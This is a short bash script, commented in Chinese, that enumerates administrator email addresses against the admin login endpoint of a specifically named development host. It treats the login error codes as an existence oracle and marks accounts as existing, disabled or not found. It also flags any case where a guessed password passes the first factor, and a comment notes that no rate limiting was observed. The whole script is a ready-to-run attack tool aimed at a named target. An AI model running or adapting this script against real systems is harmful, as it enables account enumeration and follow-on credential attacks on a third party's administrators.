#!/usr/bin/env bash
# bo-api-dev 管理端登录 邮箱存在性枚举 oracle
# 用法: ./enum_admin_email.sh candidates.txt
# 判据: 3120 WrongPasswordError = 存在; 3005 UserNotExists = 不存在; 3171 UserInactive = 存在但禁用
set -u
LIST="${1:?usage: $0 <email-list-file>}"
BASE="${BASE:-https://bo-api-dev.havanafortuna.com}"

probe() {
  local email="$1"
  curl -sk --noproxy '*' -X POST "$BASE/api/v1/admin/login" \
    -H 'Content-Type: application/json' \
    -d "{\"email\":\"$email\",\"password\":\"probe123\"}"
}

while read -r e; do
  [ -z "$e" ] && continue
  body=$(probe "$e")
  case "$body" in
    *'"code":3120'*) echo "[EXISTS]    $e  -> WrongPasswordError/3120" ;;
    *'"code":3171'*) echo "[EXISTS*]   $e  -> UserInactive/3171 (disabled)" ;;
    *'"code":3005'*) echo "[NOT-EXIST] $e  -> UserNotExists/3005" ;;
    *'"adminUserId"'*) echo "[HIT!]      $e  -> 第一因子已过: $body" ;;
    *)               echo "[??]        $e  -> $body" ;;
  esac
  sleep 1   # 实测无风控，1s 仅作礼貌间隔
done < "$LIST"
